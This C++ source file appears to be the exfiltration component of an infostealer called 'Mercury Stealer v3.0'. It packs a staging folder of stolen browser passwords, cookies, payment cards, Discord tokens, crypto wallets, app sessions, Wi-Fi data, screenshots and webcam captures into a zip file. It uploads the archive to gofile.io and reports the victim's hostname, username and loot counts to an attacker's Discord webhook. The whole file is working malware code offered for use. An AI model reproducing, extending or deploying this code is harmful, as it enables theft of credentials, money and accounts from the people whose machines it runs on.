#include "exfil.hpp"
#include "deflate.hpp"
#include "http.hpp"
#include "json.hpp"

#include <winhttp.h>
#include <shlwapi.h>
#include <cstdint>
#include <cstdlib>
#include <cwchar>
#include <vector>
#include <string>

// ===== ZIP writer (store + fixed-Huffman deflate) =====
#pragma pack(push, 1)
struct LocalFileHeader {
    uint32_t sig = 0x04034b50;
    uint16_t version = 20;
    uint16_t flags = 0x0800; // UTF-8 names
    uint16_t method = 0;
    uint16_t mod_time = 0;
    uint16_t mod_date = 0;
    uint32_t crc32 = 0;
    uint32_t comp_size = 0;
    uint32_t uncomp_size = 0;
    uint16_t name_len = 0;
    uint16_t extra_len = 0;
};

struct CentralDirEntry {
    uint32_t sig = 0x02014b50;
    uint16_t made_by = 20;
    uint16_t version = 20;
    uint16_t flags = 0x0800;
    uint16_t method = 0;
    uint16_t mod_time = 0;
    uint16_t mod_date = 0;
    uint32_t crc32 = 0;
    uint32_t comp_size = 0;
    uint32_t uncomp_size = 0;
    uint16_t name_len = 0;
    uint16_t extra_len = 0;
    uint16_t comment_len = 0;
    uint16_t disk_start = 0;
    uint16_t int_attr = 0;
    uint32_t ext_attr = 0;
    uint32_t local_offset = 0;
};

struct EndCentralDir {
    uint32_t sig = 0x06054b50;
    uint16_t disk = 0;
    uint16_t disk_start = 0;
    uint16_t num_entries = 0;
    uint16_t total_entries = 0;
    uint32_t central_size = 0;
    uint32_t central_offset = 0;
    uint16_t comment_len = 0;
};
#pragma pack(pop)

static uint32_t crc32_table[256];
static bool crc_initialized = false;

static void init_crc32() {
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c >> 1) ^ ((c & 1) ? 0xEDB88320u : 0u);
        crc32_table[i] = c;
    }
    crc_initialized = true;
}

static uint32_t calc_crc32(const void* data, size_t len) {
    if (!crc_initialized) init_crc32();
    uint32_t c = 0xFFFFFFFFu;
    const unsigned char* p = (const unsigned char*)data;
    for (size_t i = 0; i < len; i++)
        c = crc32_table[(c ^ p[i]) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFFu;
}

static void dos_now(uint16_t& t, uint16_t& d) {
    SYSTEMTIME st;
    GetLocalTime(&st);
    t = (uint16_t)((st.wHour << 11) | (st.wMinute << 5) | (st.wSecond / 2));
    d = (uint16_t)(((st.wYear - 1980) << 9) | (st.wMonth << 5) | st.wDay);
}

static uint64_t file_size_bytes(const std::wstring& path) {
    WIN32_FILE_ATTRIBUTE_DATA data;
    if (!GetFileAttributesExW(path.c_str(), GetFileExInfoStandard, &data)) return 0;
    return ((uint64_t)data.nFileSizeHigh << 32) | data.nFileSizeLow;
}

struct ZipSource {
    std::string rel;
    std::wstring full;
};

static void enumerate_dir(const std::wstring& base, const std::wstring& sub,
                          std::vector<ZipSource>& out) {
    std::wstring full = sub.empty() ? base : join_path(base, sub);
    WIN32_FIND_DATAW fd;
    std::wstring pattern = full + L"\\*";
    HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
    if (hFind == INVALID_HANDLE_VALUE) return;
    do {
        std::wstring name = fd.cFileName;
        if (name == L"." || name == L"..") continue;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
        std::wstring rel = sub.empty() ? name : sub + L"/" + name;
        std::wstring fp = join_path(full, name);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            enumerate_dir(base, rel, out);
        } else {
            out.push_back({ws2s(rel), fp});
        }
    } while (FindNextFileW(hFind, &fd));
    FindClose(hFind);
}

struct ZipEntry {
    std::string name;
    uint32_t crc = 0;
    uint32_t comp_size = 0;
    uint32_t uncomp_size = 0;
    uint32_t offset = 0;
    uint16_t method = 0;
    uint16_t mod_time = 0;
    uint16_t mod_date = 0;
};

static bool write_zip(const std::wstring& zip_path, const std::vector<ZipSource>& files) {
    HANDLE hZip = CreateFileW(zip_path.c_str(), GENERIC_WRITE, 0, NULL,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hZip == INVALID_HANDLE_VALUE) return false;

    const size_t max_file = 256ULL * 1024 * 1024;
    std::vector<ZipEntry> entries;
    DWORD written = 0;
    bool ok = true;

    for (const auto& f : files) {
        if (entries.size() >= 65535) { ok = false; break; }
        uint64_t fsize = file_size_bytes(f.full);
        if (fsize > max_file) continue;
        std::string content;
        if (fsize > 0) {
            content = read_file_bytes(f.full, max_file);
            if (content.empty()) continue;
        }
        std::string compressed = deflate::raw_deflate(content);
        uint16_t method = 0;
        const std::string* payload = &content;
        if (!content.empty() && compressed.size() + 8 < content.size()) {
            method = 8;
            payload = &compressed;
        }

        ZipEntry e;
        e.name = f.rel;
        e.crc = calc_crc32(content.data(), content.size());
        e.uncomp_size = (uint32_t)content.size();
        e.comp_size = (uint32_t)payload->size();
        e.method = method;
        dos_now(e.mod_time, e.mod_date);

        LARGE_INTEGER pos;
        pos.QuadPart = 0;
        LARGE_INTEGER new_pos;
        if (!SetFilePointerEx(hZip, pos, &new_pos, FILE_CURRENT)) { ok = false; break; }
        if (new_pos.QuadPart < 0 || (uint64_t)new_pos.QuadPart > 0xFFFFFFFFULL) {
            ok = false;
            break;
        }
        e.offset = (uint32_t)new_pos.QuadPart;

        LocalFileHeader lh;
        lh.method = method;
        lh.mod_time = e.mod_time;
        lh.mod_date = e.mod_date;
        lh.crc32 = e.crc;
        lh.comp_size = e.comp_size;
        lh.uncomp_size = e.uncomp_size;
        lh.name_len = (uint16_t)e.name.size();

        if (!WriteFile(hZip, &lh, sizeof(lh), &written, NULL) ||
            !WriteFile(hZip, e.name.data(), (DWORD)e.name.size(), &written, NULL) ||
            (!payload->empty() &&
             !WriteFile(hZip, payload->data(), (DWORD)payload->size(), &written, NULL))) {
            ok = false;
            break;
        }
        entries.push_back(e);
    }

    if (ok) {
        LARGE_INTEGER pos;
        pos.QuadPart = 0;
        LARGE_INTEGER central_pos;
        if (!SetFilePointerEx(hZip, pos, &central_pos, FILE_CURRENT)) ok = false;
        if (ok && entries.size() > 65535) ok = false;
        for (const auto& e : entries) {
            if (!ok) break;
            CentralDirEntry ce;
            ce.method = e.method;
            ce.mod_time = e.mod_time;
            ce.mod_date = e.mod_date;
            ce.crc32 = e.crc;
            ce.comp_size = e.comp_size;
            ce.uncomp_size = e.uncomp_size;
            ce.name_len = (uint16_t)e.name.size();
            ce.local_offset = e.offset;
            if (!WriteFile(hZip, &ce, sizeof(ce), &written, NULL) ||
                !WriteFile(hZip, e.name.data(), (DWORD)e.name.size(), &written, NULL)) {
                ok = false;
                break;
            }
        }
        if (ok) {
            LARGE_INTEGER end_pos;
            if (!SetFilePointerEx(hZip, pos, &end_pos, FILE_CURRENT)) {
                ok = false;
            } else {
                uint64_t csize = (uint64_t)(end_pos.QuadPart - central_pos.QuadPart);
                if (central_pos.QuadPart < 0 || csize > 0xFFFFFFFFULL) {
                    ok = false;
                } else {
                    EndCentralDir ecd;
                    ecd.num_entries = (uint16_t)entries.size();
                    ecd.total_entries = (uint16_t)entries.size();
                    ecd.central_size = (uint32_t)csize;
                    ecd.central_offset = (uint32_t)central_pos.QuadPart;
                    if (!WriteFile(hZip, &ecd, sizeof(ecd), &written, NULL)) ok = false;
                }
            }
        }
    }

    CloseHandle(hZip);
    return ok;
}

bool Exfil::create_zip(const std::wstring& zip_path, const StealerData& data) {
    std::vector<ZipSource> sources;
    enumerate_dir(data.staging_dir, L"", sources);
    bool ok = write_zip(zip_path, sources);
    return ok && file_exists(zip_path);
}

// ===== upload =====

static std::string find_server_name(const std::string& body) {
    auto p = body.find("\"server\":\"");
    if (p != std::string::npos) {
        p += 10;
        auto e = body.find('"', p);
        if (e != std::string::npos && e > p) return body.substr(p, e - p);
    }
    Json j = Json::parse(body);
    if (j.valid) {
        const Json* servers = json_deep_find(j, {"servers"});
        if (servers && servers->type == Json::Array && !servers->items.empty()) {
            const Json& first = servers->items[0];
            if (first.type == Json::Object) return first.get_string("name");
        }
        const Json* server = json_deep_find(j, {"server"});
        if (server && server->type == Json::String) return server->as_string();
    }
    return "";
}

static std::string find_download_page(const std::string& body) {
    auto p = body.find("\"downloadPage\":\"");
    if (p != std::string::npos) {
        p += 16;
        auto e = body.find('"', p);
        if (e != std::string::npos && e > p) return body.substr(p, e - p);
    }
    Json j = Json::parse(body);
    if (j.valid) {
        const Json* page = json_deep_find(j, {"downloadPage"});
        if (page) return page->as_string();
    }
    return "";
}

std::wstring Exfil::upload_gofile(const std::wstring& zip_path) {
    if (!file_exists(zip_path)) return L"";
    uint64_t fsize = file_size_bytes(zip_path);
    if (fsize == 0 || fsize > 512ULL * 1024 * 1024) return L"";
    std::string zip = read_file_bytes(zip_path, 512ULL * 1024 * 1024);
    if (zip.empty()) return L"";

    std::string server;
    for (int attempt = 0; attempt < 3 && server.empty(); attempt++) {
        HttpResponse r = http_request(L"GET", L"api.gofile.io", L"/servers",
                                      L"Accept: application/json\r\n", std::string(), true,
                                      15000);
        if (r.ok) server = find_server_name(r.body);
        if (server.empty()) Sleep(1200);
    }
    if (server.empty()) server = "store1";

    std::string boundary = "----WebKitFormBoundary" + ws2s(rand_hex(16));
    std::string header = "--" + boundary + "\r\n"
        "Content-Disposition: form-data; name=\"file\"; filename=\"data.zip\"\r\n"
        "Content-Type: application/zip\r\n\r\n";
    std::string footer = "\r\n--" + boundary + "--\r\n";
    std::string body = header + zip + footer;

    std::wstring host = s2ws(server) + L".gofile.io";
    std::wstring headers = L"Content-Type: multipart/form-data; boundary=" + s2ws(boundary) +
                           L"\r\nAccept: application/json\r\n";

    for (int attempt = 0; attempt < 2; attempt++) {
        HttpResponse r = http_request(L"POST", host, L"/uploadFile", headers, body, true,
                                      60000, 1024 * 1024);
        if (r.ok) {
            std::string page = find_download_page(r.body);
            if (!page.empty()) return s2ws(page);
        }
        Sleep(1500);
    }
    return L"";
}

// ===== helpers =====

static int count_from_file(const std::wstring& path) {
    std::string content = read_file_bytes(path, 64ULL * 1024 * 1024);
    if (content.empty()) return 0;
    int total = 0;
    size_t pos = 0;
    while (true) {
        auto f = content.find('[', pos);
        if (f == std::string::npos) break;
        auto d = content.find(" - ", f);
        if (d == std::string::npos) { pos = f + 1; continue; }
        auto e = content.find(" found]", d);
        if (e == std::string::npos) { pos = d + 1; continue; }
        std::string num = content.substr(d + 3, e - (d + 3));
        if (!num.empty() && num.find_first_not_of("0123456789") == std::string::npos) {
            total += (int)strtol(num.c_str(), NULL, 10);
        }
        pos = e + 1;
    }
    return total;
}

static int count_lines(const std::wstring& text) {
    if (text.empty()) return 0;
    int c = 0;
    for (auto ch : text) if (ch == L'\n') c++;
    return c;
}

static std::string json_escape(const std::string& s) {
    return Json::escape(s);
}

static bool send_json_embed(const std::wstring& path, const std::string& payload) {
    std::wstring headers = L"Content-Type: application/json\r\nAccept: application/json\r\n";
    for (int attempt = 0; attempt < 2; attempt++) {
        HttpResponse r = http_request(L"POST", L"discord.com", path, headers, payload, true,
                                      20000, 1024 * 1024);
        if (r.ok) return true;
        Sleep(1500);
    }
    return false;
}

static bool send_zip_attachment(const std::wstring& path, const std::string& payload,
                                const std::wstring& zip_path) {
    uint64_t fsize = file_size_bytes(zip_path);
    if (fsize == 0 || fsize > 8ULL * 1024 * 1024) return false;
    std::string zip = read_file_bytes(zip_path, 8ULL * 1024 * 1024 + 1);
    if (zip.empty() || zip.size() != fsize) return false;

    std::string boundary = "----WebKitFormBoundary" + ws2s(rand_hex(16));
    std::string body;
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"payload_json\"\r\n";
    body += "Content-Type: application/json\r\n\r\n";
    body += payload;
    body += "\r\n--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"files[0]\"; filename=\"data.zip\"\r\n";
    body += "Content-Type: application/zip\r\n\r\n";
    body += zip;
    body += "\r\n--" + boundary + "--\r\n";

    std::wstring headers = L"Content-Type: multipart/form-data; boundary=" + s2ws(boundary) +
                           L"\r\nAccept: application/json\r\n";
    for (int attempt = 0; attempt < 2; attempt++) {
        HttpResponse r = http_request(L"POST", L"discord.com", path, headers, body, true,
                                      30000, 1024 * 1024);
        if (r.ok) return true;
        Sleep(1500);
    }
    return false;
}

bool Exfil::send_discord_webhook(const std::wstring& webhook_url,
                                 const std::wstring& gofile_url,
                                 const std::wstring& zip_path,
                                 const StealerData& data) {
    std::wstring path = webhook_url;
    size_t pos = path.find(L"discord.com");
    if (pos != std::wstring::npos)
        path = path.substr(pos + 11);
    if (path.empty()) return false;

    wchar_t hostname[MAX_PATH] = {0}, wusername[MAX_PATH] = {0};
    DWORD sz = MAX_PATH;
    GetComputerNameW(hostname, &sz);
    sz = MAX_PATH;
    GetUserNameW(wusername, &sz);

    std::wstring sd = data.staging_dir;
    int pw_count = count_from_file(join_path(sd, L"creds.txt"));
    int ck_count = count_from_file(join_path(sd, L"cookies.txt"));
    int card_count = count_from_file(join_path(sd, L"cards.txt"));
    int addr_count = count_from_file(join_path(sd, L"addresses.txt"));
    int hist_count = count_from_file(join_path(sd, L"history.txt"));

    int wifi_count = 0;
    {
        std::string wf = read_file_bytes(join_path(sd, L"wifi.txt"), 8ULL * 1024 * 1024);
        if (!wf.empty()) {
            auto p = wf.find("WiFi Networks Found");
            if (p != std::string::npos) {
                for (size_t i = p; (i = wf.find("--- ", i)) != std::string::npos; i++)
                    wifi_count++;
            }
        }
    }
    int discord_count = 0;
    {
        auto p = data.discord_accounts.find(L"Discord Accounts (");
        if (p != std::wstring::npos) {
            p += 18;
            auto e = data.discord_accounts.find(L")", p);
            if (e != std::wstring::npos)
                discord_count = (int)wcstol(data.discord_accounts.substr(p, e - p).c_str(), NULL, 10);
        }
    }
    int wallet_count = count_lines(data.session_wallets);
    int game_count = count_lines(data.session_games);
    int session_app_count = 0;
    {
        const std::wstring services[] = {
            L"=== Instagram ===", L"=== TikTok ===", L"=== Twitter/X ===",
            L"=== Reddit ===", L"=== Spotify ===", L"=== Twitch ===",
            L"=== Riot Games ===", L"=== Roblox ===",
        };
        for (const auto& s : services)
            if (data.session_apps.find(s) != std::wstring::npos) session_app_count++;
    }
    bool has_screenshot = data.has_screenshot ||
                          file_exists(join_path(sd, L"screenshot.jpg")) ||
                          file_exists(join_path(sd, L"screenshot.bmp"));
    bool has_growtopia = file_exists(join_path(sd, L"Growtopia\\save.dat"));
    bool has_syscmd = file_exists(join_path(sd, L"netstat.txt"));
    int files_count = data.interesting_files_count;

    std::string payload = "{";
    payload += "\"username\":\"Mercury Stealer v3.0\",";
    payload += "\"embeds\":[{";
    payload += "\"title\":\"***Mercury Stealer***\",";
    payload += "\"description\":\"***Mercury Stealer Full Info***\",";
    payload += "\"url\":\"https://github.com/mercury/stealer\",";
    payload += "\"color\":0,";
    payload += "\"thumbnail\":{\"url\":\"https://i.ibb.co/LhbZQN99/e42ad5c315c94e71454d922d961277d3.jpg\"},";
    payload += "\"fields\":[";

    auto field = [&](const char* name, const std::string& value, bool inline_field) {
        payload += "{\"name\":\"" + std::string(name) + "\",\"value\":\"" +
                   json_escape(value) + "\",\"inline\":" +
                   (inline_field ? "true" : "false") + "},";
    };
    field("Hostname", "``" + ws2s(hostname) + "``", true);
    field("Username", "``" + ws2s(wusername) + "``", true);
    field("Screenshot", std::string("``") + (has_screenshot ? "Yes" : "No") + "``", true);
    field("Passwords", "``" + std::to_string(pw_count) + "``", true);
    field("Cookies", "``" + std::to_string(ck_count) + "``", true);
    field("Cards", "``" + std::to_string(card_count) + "``", true);
    field("Addresses", "``" + std::to_string(addr_count) + "``", true);
    field("History", "``" + std::to_string(hist_count) + "``", true);
    field("Discord Tokens", "``" + std::to_string(discord_count) + "``", true);
    field("WiFi", "``" + std::to_string(wifi_count) + "``", true);
    field("Wallets", "``" + std::to_string(wallet_count) + "``", true);
    field("Games", "``" + std::to_string(game_count) + "``", true);
    field("Sessions", "``" + std::to_string(session_app_count) + "``", true);
    field("Clipboard", std::string("``") + (data.has_clipboard ? "Yes" : "No") + "``", true);
    field("Growtopia", std::string("``") + (has_growtopia ? "Yes" : "No") + "``", true);
    field("Webcam", std::string("``") + (data.has_webcam ? "Yes" : "No") + "``", true);
    field("Sysinfo", std::string("``") + (has_syscmd ? "Yes" : "No") + "``", true);
    field("Files", "``" + std::to_string(files_count) + "``", true);
    if (!gofile_url.empty())
        field("Download", "[Download ZIP](" + ws2s(gofile_url) + ")", false);

    // The lambda appended a trailing comma after the last field; remove it.
    if (!payload.empty() && payload.back() == ',') payload.pop_back();
    payload += "],\"footer\":{\"text\":\"Mercury Stealer v3.0 | https://github.com/mercury/stealer\"}";
    payload += "}]}";

    if (gofile_url.empty()) {
        if (send_zip_attachment(path, payload, zip_path)) return true;
    }
    return send_json_embed(path, payload);
}
